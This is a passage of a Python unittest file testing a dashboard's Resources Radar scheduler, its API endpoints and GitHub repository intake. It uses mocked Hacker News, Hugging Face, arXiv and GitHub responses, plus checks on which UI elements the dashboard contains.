            # 8) UI regression guard: zero manual Apply buttons or Apply modal remain in dashboard UI
            idx_html = (SF_ROOT / "dashboard" / "index.html").read_text(encoding="utf-8")
            ri_js = (SF_ROOT / "dashboard" / "static" / "resource-intelligence.js").read_text(encoding="utf-8")
            for forbidden in ("open-apply-gate", "apply-resource-modal", "openApplyModal", "🚀 Apply", "data-ri-apply-url", "data-ri-wl-apply", "data-ri-bp-apply"):
                self.assertNotIn(forbidden, idx_html)
                self.assertNotIn(forbidden, ri_js)
        finally:
            rt.shutdown()

    def test_17_resources_radar_routes_and_independent_scheduler(self) -> None:
        rt = ControlPlaneRuntime(sf_root=self.tmp_root, storage_guard=self.guard, db=self.db, use_sandbox=False)
        rt.ensure_initialized()
        secret = "res_radar_secret"
        token = dash_server._make_session_token(secret)
        auth_headers = {
            "Host": "127.0.0.1:3456",
            "Origin": "http://127.0.0.1:3456",
            "Cookie": f"{dash_server.SESSION_COOKIE_NAME}={token}",
            "X-SF-Requested-With": "SoftwareFactory",
            "Content-Type": "application/json",
        }

        class _TestHandler(dash_server.DashboardHandler):
            _control_plane_override = rt

        def _fake_http(url: str) -> str:
            if "hn.algolia.com" in url:
                return json.dumps({
                    "hits": [{
                        "objectID": "99001",
                        "title": "Fast SQLite WAL tricks",
                        "url": "https://example.com/sqlite-wal",
                        "points": 140,
                        "num_comments": 42,
                        "created_at": "2026-12-15T01:00:00Z",
                    }]
                })
            if "huggingface.co/api/daily_papers" in url:
                return json.dumps([{
                    "paper": {
                        "id": "2612.00001",
                        "title": "Compact Agent Tool Routing",
                        "summary": "Efficient context selection for coding agents.",
                        "upvotes": 55,
                    },
                    "publishedAt": "2026-12-15T00:30:00Z",
                }])
            if "export.arxiv.org" in url:
                return (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    '<feed xmlns="http://www.w3.org/2005/Atom">'
                    '<entry>'
                    '<id>http://arxiv.org/abs/2612.12345v1</id>'
                    '<title>Automated Software Verification</title>'
                    '<summary>Systematic verification for autonomous agents.</summary>'
                    '<published>2026-12-15T00:00:00Z</published>'
                    '</entry>'
                    '</feed>'
                )
            raise AssertionError(f"Unexpected URL: {url}")

        try:
            # 1) Independent scheduled runner executes with Director disabled, checks upstreams, and skips while fresh
            with mock.patch.dict(os.environ, {"SF_ENABLE_TEST_KNOWLEDGE_RADAR": "1"}), mock.patch.object(
                rt.scout, "_http_get_text", side_effect=_fake_http
            ), mock.patch.object(
                rt.scout, "check_backend_upstreams", return_value={"checked": 0, "review": []}
            ) as mock_upstream:
                first = rt.run_scheduled_knowledge_radar(limit_per_source=4)
                self.assertTrue(first["ok"])
                self.assertGreaterEqual(first["upserted"], 3)
                self.assertEqual(first["backend_upstream"], {"checked": 0, "review": []})
                self.assertEqual(mock_upstream.call_count, 1)

                second = rt.run_scheduled_knowledge_radar(limit_per_source=4)
                self.assertTrue(second["ok"])
                self.assertTrue(second.get("skipped"))
                self.assertEqual(second.get("reason"), "fresh")
                self.assertEqual(mock_upstream.call_count, 1)

            # 2) Resources Radar HTTP endpoints (GET /api/resources/radar & POST /api/resources/radar/refresh)
            with mock.patch.object(dash_server, "_load_auth_config", return_value=("pw", secret)), mock.patch.object(
                rt.scout, "_http_get_text", side_effect=_fake_http
            ):
                st_get, _, raw_get = _dispatch_handler(_TestHandler, "GET", "/api/resources/radar?limit=20", headers=auth_headers)
                self.assertEqual(st_get, 200)
                body_get = json.loads(raw_get)
                self.assertTrue(body_get["ok"])
                self.assertGreaterEqual(body_get["total_items"], 3)
                self.assertIn("hackernews", body_get["sources_counts"])
                self.assertIn("huggingface", body_get["sources_counts"])
                self.assertIn("arxiv", body_get["sources_counts"])

                st_post, _, raw_post = _dispatch_handler(
                    _TestHandler,
                    "POST",
                    "/api/resources/radar/refresh",
                    headers=auth_headers,
                    body=json.dumps({"limit_per_source": 4}).encode("utf-8"),
                )
                self.assertEqual(st_post, 200)
                body_post = json.loads(raw_post)
                self.assertTrue(body_post["ok"])
                self.assertGreaterEqual(body_post["upserted"], 3)

            # 3) UI boundary guard: Zero-Human Resources UI (4 read-first tabs + single Drop-a-Repo bar, zero Radar duplication in Kaizen)
            idx_html = (SF_ROOT / "dashboard" / "index.html").read_text(encoding="utf-8")
            ri_js = (SF_ROOT / "dashboard" / "static" / "resource-intelligence.js").read_text(encoding="utf-8")
            kz_js = (SF_ROOT / "dashboard" / "static" / "kaizen-control.js").read_text(encoding="utf-8")
            self.assertIn("ri-intake-form", idx_html)
            self.assertIn("ri-overflow-menu", idx_html)
            self.assertIn("Radar & Watchlist", ri_js)
            self.assertIn("/api/resources/ingest", ri_js)
            self.assertIn("/api/resources/radar/refresh", ri_js)
            for removed_manual in ("data-ri-promote-repo", "data-ri-install-slot", "data-ri-wl-trial", "ri-bp-distill-btn"):
                self.assertNotIn(removed_manual, ri_js)
            self.assertNotIn("kz-scout-repo-input", kz_js)
            self.assertNotIn("kz-knowledge-refresh-btn", kz_js)
        finally:
            rt.shutdown()

    def test_18_zero_human_repo_intake_and_auto_blueprints(self) -> None:
        rt = ControlPlaneRuntime(sf_root=self.tmp_root, storage_guard=self.guard, db=self.db, use_sandbox=False)
        rt.ensure_initialized()
        secret = "res_intake_secret"
        token = dash_server._make_session_token(secret)
        auth_headers = {
            "Host": "127.0.0.1:3456",
            "Origin": "http://127.0.0.1:3456",
            "Cookie": f"{dash_server.SESSION_COOKIE_NAME}={token}",
            "X-SF-Requested-With": "SoftwareFactory",
            "Content-Type": "application/json",
        }

        class _TestHandler(dash_server.DashboardHandler):
            _control_plane_override = rt

        def _fake_gh(url: str, **_kwargs):
            if url.endswith("/commits?per_page=1"):
                return [{"sha": "a"*40}]
            if url.endswith("/repos/acme/clean-workflow"):
                return {
                    "full_name": "acme/clean-workflow",
                    "html_url": "https://github.com/acme/clean-workflow",
                    "description": "Local-first AI workflow orchestration engine for multi-step pipelines",
                    "stargazers_count": 3200,
                    "forks_count": 210,
                    "language": "TypeScript",
                    "license": {"spdx_id": "MIT"},
                    "default_branch": "main",
                    "pushed_at": "2026-12-14T10:00:00Z",
                    "topics": ["workflow-engine", "local-first", "ai-agents"],
                }
            if "/repos/acme/clean-workflow/git/trees/" in url:
                return {
                    "tree": [
                        {"path": "README.md", "type": "blob"},
                        {"path": "package.json", "type": "blob"},
                        {"path": "src/scheduler/engine.ts", "type": "blob"},
                        {"path": "src/storage/sqlite.ts", "type": "blob"},
                        {"path": "tests/engine.test.ts", "type": "blob"},
                    ]
                }
            if "/repos/acme/clean-workflow/contents/README.md" in url:
                import base64
                raw = "# Clean Workflow\nLocal-first scheduler with SQLite WAL persistence and retry queues.\n"
                return {"encoding": "base64", "content": base64.b64encode(raw.encode()).decode()}
            if "/repos/acme/clean-workflow/contents/package.json" in url:
                import base64
                raw = json.dumps({"name": "clean-workflow", "scripts": {"test": "vitest"}})
                return {"encoding": "base64", "content": base64.b64encode(raw.encode()).decode()}
            if "/repos/acme/clean-workflow/contents/" in url:
                raise RuntimeError("404")
            raise AssertionError(f"Unexpected GitHub API URL: {url}")

        try:
            # 1) Single-link intake auto-distills 0-disk Blueprint, syncs Watchlist + Registry + AI Index
            with mock.patch.object(dash_server, "_load_auth_config", return_value=("pw", secret)), mock.patch.object(
                rt.scout, "_github_get_json", side_effect=_fake_gh
            ):
                st_ok, _, raw_ok = _dispatch_handler(
                    _TestHandler,
                    "POST",
                    "/api/resources/ingest",
                    headers=auth_headers,
                    body=json.dumps({"repo_url": "https://github.com/acme/clean-workflow"}).encode("utf-8"),
                )
                self.assertEqual(st_ok, 200, raw_ok)
                res = json.loads(raw_ok)
                self.assertTrue(res["ok"])
                self.assertEqual(res["repo_full_name"], "acme/clean-workflow")
                self.assertEqual(res["outcome"], "blueprint_and_watchlist")
                self.assertIn("blueprint_distilled", res["actions_taken"])
                self.assertIn("ai_index_updated", res["actions_taken"])
                self.assertIsNotNone(res["blueprint"])

                # Invalid URL -> 400
                st_bad, _, _ = _dispatch_handler(
                    _TestHandler,
                    "POST",
                    "/api/resources/ingest",
                    headers=auth_headers,
                    body=json.dumps({"repo_url": "not-a-valid-repo"}).encode("utf-8"),
                )
                self.assertEqual(st_bad, 400)

            # 2) Auto-blueprint distillation picks up user_starred candidates lacking blueprints & skips existing ones
            rt.scout.upsert_candidate(
                {
                    "full_name": "acme/starred-gem",
                    "html_url": "https://github.com/acme/starred-gem",
                    "description": "Zero-bloat developer studio",
                    "stargazers_count": 120,
                    "language": "Python",
                    "license": {"spdx_id": "MIT"},
                    "pushed_at": "2026-12-14T10:00:00Z",
                    "topics": ["developer-tools"],
                },
                allow_low_stars=True,
                source_tag="user_starred",
            )
            with mock.patch.object(
                rt.scout,
                "distill_repo_blueprint",
                return_value={"ok": True, "blueprint": {"repo_full_name": "acme/starred-gem"}},
            ) as mock_distill:
                auto_res = rt.scout.auto_distill_top_blueprints(max_per_run=2)
                self.assertEqual(auto_res["distilled"], ["acme/starred-gem"])
                self.assertEqual(mock_distill.call_count, 1)

            # 3) Scheduled 6h Radar triggers Stars sync + auto-distill when enabled
            with mock.patch.dict(os.environ, {"SF_ENABLE_TEST_KNOWLEDGE_RADAR": "1"}), mock.patch.object(
                rt.scout, "refresh_multi_source_knowledge_radar", return_value={"ok": True, "upserted": 4, "total_items": 4}
            ), mock.patch.object(
                rt.scout, "check_backend_upstreams", return_value={"checked": 0, "review": []}
            ), mock.patch.object(
                rt.scout, "sync_user_starred_repos", return_value={"ok": True, "fetched": 2, "direct_code": 0, "watchlisted": 2}
            ) as mock_stars, mock.patch.object(
                rt.scout, "auto_distill_top_blueprints", return_value={"ok": True, "distilled": ["acme/starred-gem"], "errors": []}
            ) as mock_auto_bp:
                sched = rt.run_scheduled_knowledge_radar(force=True, sync_starred=True)
                self.assertTrue(sched["ok"])
                self.assertEqual(mock_stars.call_count, 1)
                self.assertEqual(mock_auto_bp.call_count, 1)
                self.assertEqual(sched["starred_sync"]["fetched"], 2)
                self.assertEqual(sched["auto_blueprints"]["distilled"], ["acme/starred-gem"])
        finally:
            rt.shutdown()


if __name__ == "__main__":
    unittest.main()
